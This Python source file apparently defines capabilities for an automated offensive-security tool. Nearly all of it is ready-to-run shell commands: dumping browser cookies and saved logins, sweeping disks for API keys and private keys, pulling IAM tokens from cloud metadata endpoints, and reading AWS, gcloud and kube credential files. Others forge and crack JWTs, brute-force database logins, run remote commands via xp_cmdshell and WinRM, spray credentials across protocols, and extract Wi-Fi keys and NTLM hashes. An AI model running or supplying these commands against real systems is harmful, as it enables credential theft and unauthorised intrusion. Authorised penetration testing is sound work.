            ("printf", "printf 'key4\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 7 -name 'key4.db' 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Strings Mine", "credentials_browser_strings.txt", [
            ("printf", "printf 'strings\\n' > {tmp}"),
            ("bash", "f=$(find {path} -maxdepth 7 -name 'Login Data' 2>/dev/null | head -1); [ -n \"$f\" ] && strings \"$f\" | grep -E '^https?://' | head -30 >> {tmp}"),
            cl("^https?://"),
        ], network=False),
        op("Cookie Dump", "credentials_browser_cookiedump.txt", [
            ("printf", "printf 'dump\\n' > {tmp}"),
            ("bash", "sqlite3 {artifacts}/Cookies 'select host_key,name,value from cookies limit 60;' >> {tmp} 2>&1"),
            cl("\\|"),
        ], network=False),
        op("Cred Bundle", "credentials_browser_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "sqlite3 {artifacts}/LoginData 'select origin_url,username_value,password_value from logins;' > {artifacts}/browser_creds.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/browser_creds.txt >> {tmp} 2>/dev/null"),
            cl("http"),
        ], artifact=("{artifacts}/browser_creds.txt", "txt"), network=False),
    ])

cap("credentials.secret-scan-filesystem", "SECRET SCAN FILESYSTEM",
    "Sweep the filesystem for embedded secrets",
    "R1", "silent", [{"key": "path", "type": "path", "required": False, "default": "/home"}], [
        op("Gitleaks", "credentials_secret_gitleaks.txt", [
            ("printf", "printf 'gitleaks\\n' > {tmp}"),
            ("gitleaks", "gitleaks detect --source {path} --no-git --report-format json --report-path {artifacts}/leaks.json >> {tmp} 2>&1"),
            cl("leaks|Secret|RuleID"),
        ], artifact=("{artifacts}/leaks.json", "json"), network=False),
        op("Trufflehog", "credentials_secret_trufflehog.txt", [
            ("printf", "printf 'trufflehog\\n' > {tmp}"),
            ("trufflehog", "trufflehog filesystem --directory={path} --json >> {tmp} 2>&1"),
            cl("DetectorName|Raw|Verified"),
        ], network=False),
        op("Aws Keys", "credentials_secret_aws.txt", [
            ("printf", "printf 'aws\\n' > {tmp}"),
            ("bash", "grep -rEoh 'AKIA[0-9A-Z]{16}' {path} 2>/dev/null | sort -u >> {tmp}"),
            cl("AKIA"),
        ], network=False),
        op("Github Tokens", "credentials_secret_github.txt", [
            ("printf", "printf 'gh\\n' > {tmp}"),
            ("bash", "grep -rEoh 'gh[pousr]_[A-Za-z0-9]{20,}' {path} 2>/dev/null | sort -u >> {tmp}"),
            cl("gh[pousr]_"),
        ], network=False),
        op("Private Keys", "credentials_secret_keys.txt", [
            ("printf", "printf 'keys\\n' > {tmp}"),
            ("bash", "grep -rl 'BEGIN.*PRIVATE KEY' {path} 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Jwt Tokens", "credentials_secret_jwt.txt", [
            ("printf", "printf 'jwt\\n' > {tmp}"),
            ("bash", "grep -rEoh 'eyJ[A-Za-z0-9_-]{10,}\\.[A-Za-z0-9_-]{10,}\\.[A-Za-z0-9_-]{5,}' {path} 2>/dev/null | sort -u | head -20 >> {tmp}"),
            cl("^eyJ"),
        ], network=False),
        op("Slack Stripe", "credentials_secret_slack.txt", [
            ("printf", "printf 'slack\\n' > {tmp}"),
            ("bash", "grep -rEoh 'xox[baprs]-[0-9A-Za-z-]+|(sk|pk)_(live|test)_[0-9A-Za-z]+' {path} 2>/dev/null | sort -u | head -20 >> {tmp}"),
            cl("xox|sk_live|sk_test"),
        ], network=False),
        op("Db Urls", "credentials_secret_dburi.txt", [
            ("printf", "printf 'dburi\\n' > {tmp}"),
            ("bash", "grep -rEoh '(postgres|mysql|mongodb|redis)://[^[:space:]]+:[^[:space:]]+@[^[:space:]]+' {path} 2>/dev/null | sort -u | head -20 >> {tmp}"),
            cl("://"),
        ], network=False),
        op("Dotenv Files", "credentials_secret_env.txt", [
            ("printf", "printf 'env\\n' > {tmp}"),
            ("bash", "find {path} -maxdepth 5 -name '.env*' -type f 2>/dev/null | head -20 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Generic Secret", "credentials_secret_generic.txt", [
            ("printf", "printf 'generic\\n' > {tmp}"),
            ("bash", "grep -rniE '(api[_-]?key|secret|token)[[:space:]]*[:=][[:space:]]*[A-Za-z0-9_-]{12,}' {path} 2>/dev/null | head -30 >> {tmp}"),
            cl("key|secret|token"),
        ], network=False),
        op("Leak Bundle", "credentials_secret_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "grep -rEoh 'AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{20,}|xox[baprs]-[0-9A-Za-z-]+|(sk|pk)_(live|test)_[0-9A-Za-z]+|eyJ[A-Za-z0-9_-]{10,}' {path} 2>/dev/null | sort -u > {artifacts}/secrets.txt"),
            ("bash", "cat {artifacts}/secrets.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/secrets.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/secrets.txt", "txt"), network=False),
    ])

cap("credentials.cloud-credential-probe", "CLOUD CREDENTIAL PROBE",
    "Probe cloud credential stores and metadata endpoints",
    "R1", "low", [{"key": "target", "type": "target", "required": False, "default": "127.0.0.1"},
                  {"key": "bucket", "type": "text", "required": False}], [
        op("Imds Probe", "credentials_cloud_imds.txt", [
            ("printf", "printf 'imds\\n' > {tmp}"),
            ("curl", "curl -s --max-time 4 --connect-timeout 2 http://169.254.169.254/latest/meta-data/ >> {tmp} 2>&1"),
            cl("ami|instance|iam|security"),
        ]),
        op("Imds Role", "credentials_cloud_imds_role.txt", [
            ("printf", "printf 'role\\n' > {tmp}"),
            ("curl", "curl -s --max-time 4 http://169.254.169.254/latest/meta-data/iam/security-credentials/ >> {tmp} 2>&1"),
            cl("^[A-Za-z0-9_-]+$"),
        ]),
        op("Imds Creds", "credentials_cloud_imds_creds.txt", [
            ("printf", "printf 'creds\\n' > {tmp}"),
            ("bash", "r=$(curl -s --max-time 4 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null | head -1); [ -n \"$r\" ] && curl -s --max-time 5 \"http://169.254.169.254/latest/meta-data/iam/security-credentials/$r\" >> {tmp}"),
            cl("AccessKeyId|SecretAccessKey|Token"),
        ], success="AccessKeyId"),
        op("Imds Userdata", "credentials_cloud_userdata.txt", [
            ("printf", "printf 'userdata\\n' > {tmp}"),
            ("curl", "curl -s --max-time 4 http://169.254.169.254/latest/user-data >> {tmp} 2>&1"),
            cl("#!/|password|key"),
        ]),
        op("Gcp Metadata", "credentials_cloud_gcp.txt", [
            ("printf", "printf 'gcp\\n' > {tmp}"),
            ("curl", "curl -s --max-time 4 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token >> {tmp} 2>&1"),
            cl("access_token|expires_in"),
        ]),
        op("Azure Metadata", "credentials_cloud_azure.txt", [
            ("printf", "printf 'azure\\n' > {tmp}"),
            ("curl", "curl -s --max-time 4 -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' >> {tmp} 2>&1"),
            cl("access_token"),
        ]),
        op("Aws Files", "credentials_cloud_awsfiles.txt", [
            ("printf", "printf 'awsfiles\\n' > {tmp}"),
            ("bash", "cat ~/.aws/credentials ~/.aws/config 2>/dev/null >> {tmp}"),
            cl("aws_access_key|region"),
        ], network=False),
        op("Gcp Files", "credentials_cloud_gcpfiles.txt", [
            ("printf", "printf 'gcpfiles\\n' > {tmp}"),
            ("bash", "cat ~/.config/gcloud/application_default_credentials.json 2>/dev/null >> {tmp}"),
            cl("client_id|refresh_token"),
        ], network=False),
        op("Kube Files", "credentials_cloud_kube.txt", [
            ("printf", "printf 'kube\\n' > {tmp}"),
            ("bash", "cat ~/.kube/config 2>/dev/null | grep -E 'server:|token:' >> {tmp}"),
            cl("server:|token:"),
        ], network=False),
        op("S3 Bucket", "credentials_cloud_s3.txt", [
            ("printf", "printf 's3 %s\\n' '{bucket}' > {tmp}"),
            ("curl", "curl -s --max-time 10 -o /dev/null -w '%{http_code}\\n' 'https://{bucket}.s3.amazonaws.com/' >> {tmp} 2>&1"),
            ("curl", "curl -s --max-time 10 'https://{bucket}.s3.amazonaws.com/' | head -20 >> {tmp} 2>&1"),
            cl("^200|ListBucketResult|Key"),
        ]),
        op("Cloud Bundle", "credentials_cloud_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo '# aws'; cat ~/.aws/credentials 2>/dev/null; echo '# gcp'; cat ~/.config/gcloud/application_default_credentials.json 2>/dev/null; echo '# kube'; cat ~/.kube/config 2>/dev/null; } > {artifacts}/cloud_creds.txt"),
            ("sha256sum", "sha256sum {artifacts}/cloud_creds.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/cloud_creds.txt", "txt"), network=False),
    ])

cap("credentials.jwt-token-audit", "JWT TOKEN AUDIT",
    "Decode, attack and forge JWT tokens",
    "R1", "low", [{"key": "token", "type": "text", "required": True},
                  {"key": "url", "type": "url", "required": False}], [
        op("Decode Header", "credentials_jwt_header.txt", [
            ("printf", "printf '%s\\n' '{token}' > {tmp}"),
            ("bash", "echo '{token}' | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null >> {tmp}"),
            cl("alg|typ"),
        ], network=False),
        op("Decode Payload", "credentials_jwt_payload.txt", [
            ("printf", "printf '%s\\n' '{token}' > {tmp}"),
            ("bash", "echo '{token}' | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null >> {tmp}"),
            cl("sub|iat|exp|role|admin"),
        ], network=False),
        op("None Alg Forge", "credentials_jwt_none.txt", [
            ("printf", "printf 'forge\\n' > {tmp}"),
            ("bash", "h=$(echo '{token}' | cut -d. -f1); p=$(echo '{token}' | cut -d. -f2); echo \"$h.$p.\" >> {tmp}"),
            ("bash", "echo '{token}' | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null | sed 's/\"alg\":\"[^\"]*\"/\"alg\":\"none\"/' | base64 -w0 | tr '/+' '_-' | tr -d '=' > {artifacts}/none_header.txt"),
            cl("[A-Za-z0-9_-]+\\."),
        ], artifact=("{artifacts}/none_header.txt", "txt"), network=False),
        op("Hs256 Crack", "credentials_jwt_crack.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("bash", "echo '{token}' > {artifacts}/jwt.txt"),
            ("hashcat", "hashcat -m 16500 -a 0 {artifacts}/jwt.txt {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Jwt Tool Attack", "credentials_jwt_tool.txt", [
            ("printf", "printf 'jwttool\\n' > {tmp}"),
            ("jwt_tool", "jwt_tool '{token}' -M at >> {tmp} 2>&1"),
            cl("VULN|EXPLOIT|alg"),
        ], network=False),
        op("Kid Inject", "credentials_jwt_kid.txt", [
            ("printf", "printf 'kid\\n' > {tmp}"),
            ("jwt_tool", "jwt_tool '{token}' -I -hc kid -hv '../../../../etc/passwd' >> {tmp} 2>&1"),
            cl("kid|traversal"),
        ], network=False),
        op("Replay Test", "credentials_jwt_replay.txt", [
            ("printf", "printf 'replay\\n' > {tmp}"),
            ("curl", "curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 15 -H 'Authorization: Bearer {token}' '{url}' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Tampered Test", "credentials_jwt_tamper.txt", [
            ("printf", "printf 'tamper\\n' > {tmp}"),
            ("curl", "curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 15 -H 'Authorization: Bearer {token}x' '{url}' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Jwks Probe", "credentials_jwt_jwks.txt", [
            ("printf", "printf 'jwks\\n' > {tmp}"),
            ("curl", "curl -sk --max-time 10 '{url}/.well-known/jwks.json' >> {tmp} 2>&1"),
            cl("keys|n:|e:"),
        ]),
        op("Secret Hunt", "credentials_jwt_secret.txt", [
            ("printf", "printf 'secret\\n' > {tmp}"),
            ("bash", "grep -rniE 'jwt[_-]?secret|JWT_SECRET' /var/www /opt 2>/dev/null | head -10 >> {tmp}"),
            cl("secret"),
        ], network=False),
        op("Token Record", "credentials_jwt_record.txt", [
            ("printf", "printf 'record\\n' > {tmp}"),
            ("bash", "{ echo '{token}'; echo '# header'; echo '{token}' | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null; echo; echo '# payload'; echo '{token}' | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; } > {artifacts}/jwt_record.txt"),
            ("sha256sum", "sha256sum {artifacts}/jwt_record.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/jwt_record.txt", "txt"), network=False),
    ])

cap("credentials.database-cred-test", "DATABASE CRED TEST",
    "Test database credentials across engines",
    "R2", "medium", [{"key": "rhost", "type": "target", "required": True},
                     {"key": "username", "type": "username", "required": False, "default": "root"},
                     {"key": "password", "type": "password", "required": False, "default": ""}], [
        op("Port Fingerprint", "credentials_db_ports.txt", [
            ("printf", "printf 'ports %s\\n' '{rhost}' > {tmp}"),
            ("nmap", "nmap -Pn -sV -p 1433,3306,5432,6379,27017,11211 '{rhost}' >> {tmp} 2>&1"),
            cl("open|mysql|mssql|redis"),
        ]),
        op("Mssql Test", "credentials_db_mssql.txt", [
            ("printf", "printf 'mssql\\n' > {tmp}"),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d|STATUS"),
        ]),
        op("Mssql Query", "credentials_db_mssql_query.txt", [
            ("printf", "printf 'query\\n' > {tmp}"),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -q 'select @@version' >> {tmp} 2>&1"),
            cl("Microsoft SQL Server"),
        ]),
        op("Mssql Xpcmdshell", "credentials_db_xpcmdshell.txt", [
            ("printf", "printf 'xp\\n' > {tmp}"),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Mysql Test", "credentials_db_mysql.txt", [
            ("printf", "printf 'mysql\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{rhost}' -u '{username}' -p'{password}' -e 'select version();' >> {tmp} 2>&1"),
            cl("^[0-9]\\.[0-9]|ERROR"),
        ]),
        op("Mysql Empty", "credentials_db_mysql_empty.txt", [
            ("printf", "printf 'empty\\n' > {tmp}"),
            ("nmap", "nmap -Pn -p 3306 --script mysql-empty-password,mysql-info '{rhost}' >> {tmp} 2>&1"),
            cl("empty password|root"),
        ]),
        op("Postgres Test", "credentials_db_postgres.txt", [
            ("printf", "printf 'pg\\n' > {tmp}"),
            ("bash", "PGPASSWORD='{password}' timeout 15 psql -h '{rhost}' -U '{username}' -c 'select version();' >> {tmp} 2>&1"),
            cl("PostgreSQL|ERROR"),
        ]),
        op("Redis Test", "credentials_db_redis.txt", [
            ("printf", "printf 'redis\\n' > {tmp}"),
            ("bash", "timeout 10 redis-cli -h '{rhost}' -a '{password}' ping >> {tmp} 2>&1"),
            cl("PONG|NOAUTH|WRONGPASS"),
        ]),
        op("Mongo Test", "credentials_db_mongo.txt", [
            ("printf", "printf 'mongo\\n' > {tmp}"),
            ("bash", "timeout 15 mongosh --host '{rhost}' --quiet --eval 'db.version()' >> {tmp} 2>&1"),
            cl("^[0-9]\\.[0-9]|MongoNetworkError"),
        ]),
        op("Mysql Brute", "credentials_db_mysql_brute.txt", [
            ("printf", "printf 'brute\\n' > {tmp}"),
            ("hydra", "hydra -l root -P {wl:passwords} -t 4 -f '{rhost}' mysql >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Db Bundle", "credentials_db_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "cat {outdir}/credentials_db_*.txt 2>/dev/null | grep -iE 'SUCCESS|PONG|PostgreSQL|password:' | sort -u > {artifacts}/db_valid.txt"),
            ("bash", "cat {artifacts}/db_valid.txt >> {tmp} 2>/dev/null"),
            cl("SUCCESS|PONG|password:"),
        ], artifact=("{artifacts}/db_valid.txt", "txt")),
        op("Mssql Brute", "credentials_db_mssql_brute.txt", [
            ("printf", "printf 'mbrute\\n' > {tmp}"),
            ("nxc", "nxc mssql '{rhost}' -u sa -p {wl:passwords} --continue-on-success >> {tmp} 2>&1"),
            cl("SUCCESS"),
        ], timeout_class="long"),
    ], timeout=3600)

cap("credentials.credential-reuse-test", "CREDENTIAL REUSE TEST",
    "Test recovered credentials across every protocol",
    "R2", "screaming", [{"key": "rhost", "type": "target", "required": True},
                        {"key": "username", "type": "username", "required": True},
                        {"key": "password", "type": "password", "required": True},
                        {"key": "hash", "type": "text", "required": False}], [
        op("Smb Test", "credentials_reuse_smb.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ], success="SUCCESS"),
        op("Winrm Test", "credentials_reuse_winrm.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ]),
        op("Mssql Test", "credentials_reuse_mssql.txt", [
            seed_r(),
            ("nxc", "nxc mssql '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ]),
        op("Ldap Test", "credentials_reuse_ldap.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS"),
        ]),
        op("Ssh Test", "credentials_reuse_ssh.txt", [
            seed_r(),
            ("bash", "timeout 20 sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=8 '{username}@{rhost}' id >> {tmp} 2>&1"),
            cl("uid="),
        ], success="uid="),
        op("Rdp Test", "credentials_reuse_rdp.txt", [
            seed_r(),
            ("nxc", "nxc rdp '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|STATUS"),
        ]),
        op("Ftp Test", "credentials_reuse_ftp.txt", [
            seed_r(),
            ("nxc", "nxc ftp '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("SUCCESS|STATUS"),
        ]),
        op("Mysql Test", "credentials_reuse_mysql.txt", [
            seed_r(),
            ("bash", "timeout 15 mysql -h '{rhost}' -u '{username}' -p'{password}' -e 'select 1;' >> {tmp} 2>&1"),
            cl("^[0-9]|ERROR 1045"),
        ]),
        op("Smb Hash", "credentials_reuse_hash.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -H '{hash}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ]),
        op("Winrm Hash", "credentials_reuse_winrmhash.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -H '{hash}' >> {tmp} 2>&1"),
            cl("SUCCESS|Pwn3d"),
        ]),
        op("Winrm Shell", "credentials_reuse_winrmshell.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -x 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|SUCCESS"),
        ]),
        op("Reuse Bundle", "credentials_reuse_bundle.txt", [
            seed_r(),
            ("bash", "cat {outdir}/credentials_reuse_*.txt 2>/dev/null | grep -iE 'SUCCESS|Pwn3d|uid=' | sort -u > {artifacts}/reuse.txt"),
            ("bash", "cat {artifacts}/reuse.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/reuse.txt >> {tmp}"),
            cl("^[0-9]|SUCCESS|uid="),
        ], artifact=("{artifacts}/reuse.txt", "txt")),
    ], timeout=3600)

cap("credentials.wordlist-preparation", "WORDLIST PREPARATION",
    "Build targeted wordlists from site and identity data",
    "R0", "silent", [{"key": "target", "type": "target", "required": False, "default": ""},
                     {"key": "domain", "type": "domain", "required": False}], [
        op("Cewl Site", "credentials_wordlist_cewl.txt", [
            ("printf", "printf 'cewl\\n' > {tmp}"),
            ("cewl", "timeout 120 cewl -d 2 -m 4 -w {artifacts}/cewl.txt 'http://{domain}' >> {tmp} 2>&1"),
            ("bash", "wc -l {artifacts}/cewl.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/cewl.txt", "txt")),
        op("Cewl Emails", "credentials_wordlist_emails.txt", [
            ("printf", "printf 'emails\\n' > {tmp}"),
            ("cewl", "timeout 120 cewl -e -n -d 2 -w {artifacts}/emails.txt 'http://{domain}' >> {tmp} 2>&1"),
            cl("^[0-9]|@"),
        ], artifact=("{artifacts}/emails.txt", "txt")),
        op("Domain Mutate", "credentials_wordlist_mutate.txt", [
            ("printf", "printf 'mutate\\n' > {tmp}"),
            ("bash", "d=$(echo '{domain}' | cut -d. -f1); for s in '' '1' '123' '!' '@' \"$d\"; do echo \"$d$s\"; echo \"$d${s}2024\"; done > {artifacts}/domain_words.txt"),
            ("bash", "cat {artifacts}/domain_words.txt >> {tmp} 2>/dev/null"),
            cl("^[A-Za-z0-9]"),
        ], artifact=("{artifacts}/domain_words.txt", "txt"), network=False),
        op("Best64 Rules", "credentials_wordlist_rules.txt", [
            ("printf", "printf 'rules\\n' > {tmp}"),
            ("hashcat", "hashcat -r {wl:best64} {wl:rockyou} --stdout 2>/dev/null | head -2000 > {artifacts}/mutated.txt"),
            ("bash", "wc -l {artifacts}/mutated.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/mutated.txt", "txt"), network=False),
        op("Mask Generate", "credentials_wordlist_mask.txt", [
            ("printf", "printf 'mask\\n' > {tmp}"),
            ("hashcat", "hashcat -a 3 '?u?l?l?l?l?d?d' --stdout 2>/dev/null | head -5000 > {artifacts}/mask.txt"),
            ("bash", "wc -l {artifacts}/mask.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/mask.txt", "txt"), network=False),
        op("Crunch Generate", "credentials_wordlist_crunch.txt", [
            ("printf", "printf 'crunch\\n' > {tmp}"),
            ("bash", "timeout 30 crunch 6 8 abc123 -o {artifacts}/crunch.txt 2>/dev/null >> {tmp}"),
            ("bash", "wc -l {artifacts}/crunch.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/crunch.txt", "txt"), network=False),
        op("Username Formats", "credentials_wordlist_users.txt", [
            ("printf", "printf 'users\\n' > {tmp}"),
            ("bash", "awk -F'[ .]' '{print $1; print $1\".\"$2; print $1$2; print substr($1,1,1)$2}' {wl:users} 2>/dev/null | sort -u > {artifacts}/user_formats.txt"),
            ("bash", "head -20 {artifacts}/user_formats.txt >> {tmp}"),
            cl("^[a-z]"),
        ], artifact=("{artifacts}/user_formats.txt", "txt"), network=False),
        op("Dedupe Merge", "credentials_wordlist_merge.txt", [
            ("printf", "printf 'merge\\n' > {tmp}"),
            ("bash", "cat {artifacts}/cewl.txt {artifacts}/domain_words.txt {artifacts}/mutated.txt 2>/dev/null | sort -u > {artifacts}/combined.txt"),
            ("bash", "wc -l {artifacts}/combined.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/combined.txt", "txt"), network=False),
        op("Length Filter", "credentials_wordlist_filter.txt", [
            ("printf", "printf 'filter\\n' > {tmp}"),
            ("bash", "cat {artifacts}/combined.txt 2>/dev/null | awk 'length($0)>=6 && length($0)<=20' | head -5000 > {artifacts}/filtered.txt"),
            ("bash", "wc -l {artifacts}/filtered.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/filtered.txt", "txt"), network=False),
        op("Wordlist Stats", "credentials_wordlist_stats.txt", [
            ("printf", "printf 'stats\\n' > {tmp}"),
            ("bash", "for f in {artifacts}/*.txt; do printf '%s %s\\n' \"$(wc -l < \"$f\")\" \"$(basename $f)\"; done 2>/dev/null >> {tmp}"),
            cl("^[0-9]+ "),
        ], network=False),
        op("Final Wordlist", "credentials_wordlist_final.txt", [
            ("printf", "printf 'final\\n' > {tmp}"),
            ("bash", "cat {artifacts}/filtered.txt {artifacts}/user_formats.txt 2>/dev/null | sort -u > {artifacts}/final_wordlist.txt"),
            ("bash", "wc -l {artifacts}/final_wordlist.txt >> {tmp}"),
            ("sha256sum", "sha256sum {artifacts}/final_wordlist.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/final_wordlist.txt", "txt"), network=False),
    ], timeout=1800)

cap("credentials.wireless-credential-audit", "WIRELESS CREDENTIAL AUDIT",
    "Audit wireless interfaces and stored wireless secrets",
    "R1", "silent", [{"key": "capture", "type": "file", "required": False}], [
        op("Interface Info", "credentials_wireless_iface.txt", [
            ("printf", "printf 'iface\\n' > {tmp}"),
            ("bash", "iw dev 2>/dev/null | grep -E 'Interface|type' >> {tmp}"),
            cl("Interface|type"),
        ], network=False),
        op("Rfkill", "credentials_wireless_rfkill.txt", [
            ("printf", "printf 'rfkill\\n' > {tmp}"),
            ("bash", "rfkill list 2>/dev/null >> {tmp}"),
            cl("phy|Soft blocked"),
        ], network=False),
        op("Monitor Check", "credentials_wireless_monitor.txt", [
            ("printf", "printf 'monitor\\n' > {tmp}"),
            ("bash", "iw dev 2>/dev/null | grep -c monitor >> {tmp}"),
            cl("^[0-9]"),
        ], network=False),
        op("Supplicant Conf", "credentials_wireless_supplicant.txt", [
            ("printf", "printf 'supp\\n' > {tmp}"),
            ("bash", "grep -hE 'ssid|psk' /etc/wpa_supplicant/*.conf 2>/dev/null >> {tmp}"),
            cl("ssid|psk"),
        ], network=False),
        op("Networkmanager Keys", "credentials_wireless_nm.txt", [
            ("printf", "printf 'nm\\n' > {tmp}"),
            ("bash", "grep -rhE 'psk=|ssid=' /etc/NetworkManager/system-connections/ 2>/dev/null >> {tmp}"),
            cl("psk|ssid"),
        ], network=False),
        op("Nmcli Saved", "credentials_wireless_nmcli.txt", [
            ("printf", "printf 'nmcli\\n' > {tmp}"),
            ("bash", "nmcli -s -g NAME,PASSWORD connection show 2>/dev/null >> {tmp}"),
            cl(":"),
        ], network=False),
        op("Capture Inventory", "credentials_wireless_capture.txt", [
            ("printf", "printf 'cap\\n' > {tmp}"),
            ("bash", "ls -la '{capture}' 2>/dev/null >> {tmp}"),
            cl("^[d-]"),
        ], network=False),
        op("Convert Capture", "credentials_wireless_convert.txt", [
            ("printf", "printf 'conv\\n' > {tmp}"),
            ("hcxpcapngtool", "hcxpcapngtool -o {artifacts}/wl.22000 '{capture}' >> {tmp} 2>&1"),
            cl("^[0-9]|written"),
        ], artifact=("{artifacts}/wl.22000", "22000"), network=False),
        op("Crack Capture", "credentials_wireless_crack.txt", [
            ("printf", "printf 'crack\\n' > {tmp}"),
            ("hashcat", "hashcat -m 22000 -a 0 {artifacts}/wl.22000 {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long", network=False),
        op("Psk Mine", "credentials_wireless_psk.txt", [
            ("printf", "printf 'psk\\n' > {tmp}"),
            ("bash", "grep -rhoE 'psk=\"[^\"]+\"' /etc/NetworkManager/ 2>/dev/null >> {tmp}"),
            cl("psk="),
        ], network=False),
        op("Wireless Bundle", "credentials_wireless_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo '# supplicant'; cat /etc/wpa_supplicant/*.conf 2>/dev/null; echo '# nm'; grep -rhE 'psk=|ssid=' /etc/NetworkManager/system-connections/ 2>/dev/null; } > {artifacts}/wireless_creds.txt"),
            ("sha256sum", "sha256sum {artifacts}/wireless_creds.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/wireless_creds.txt", "txt"), network=False),
    ])

cap("credentials.hash-extraction-pcap", "HASH EXTRACTION PCAP",
    "Extract credentials and hashes from packet captures",
    "R1", "silent", [{"key": "capture", "type": "file", "required": True}], [
        op("Capture Check", "credentials_pcap_check.txt", [
            ("printf", "printf 'cap=%s\\n' '{capture}' > {tmp}"),
            ("file", "file '{capture}' >> {tmp} 2>&1"),
            ("capinfos", "capinfos -c '{capture}' 2>/dev/null >> {tmp}"),
            cl("pcap|packets"),
        ], network=False),
        op("Ntlm Challenge", "credentials_pcap_ntlm.txt", [
            ("printf", "printf 'ntlm\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'ntlmssp.messagetype==2' -T fields -e ntlmssp.ntlmserverchallenge 2>/dev/null | sort -u >> {tmp}"),
            cl("^[0-9a-f]{16}"),
        ], network=False),
        op("Ntlmv2 Response", "credentials_pcap_ntlmv2.txt", [
            ("printf", "printf 'ntlmv2\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'ntlmssp.messagetype==3' -T fields -e ntlmssp.auth.username -e ntlmssp.auth.domain -e ntlmssp.ntlmv2_response 2>/dev/null >> {tmp}"),
            cl("^[A-Za-z]"),
        ], artifact=("{artifacts}/ntlmv2.txt", "txt"), network=False),
        op("Http Basic", "credentials_pcap_basic.txt", [
            ("printf", "printf 'basic\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'http.authorization' -T fields -e http.authorization 2>/dev/null | sort -u >> {tmp}"),
            cl("Basic "),
        ], network=False),
        op("Http Post", "credentials_pcap_post.txt", [
            ("printf", "printf 'post\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'http.request.method==POST' -T fields -e http.file_data 2>/dev/null | head -40 >> {tmp}"),
            cl("user|pass|login"),
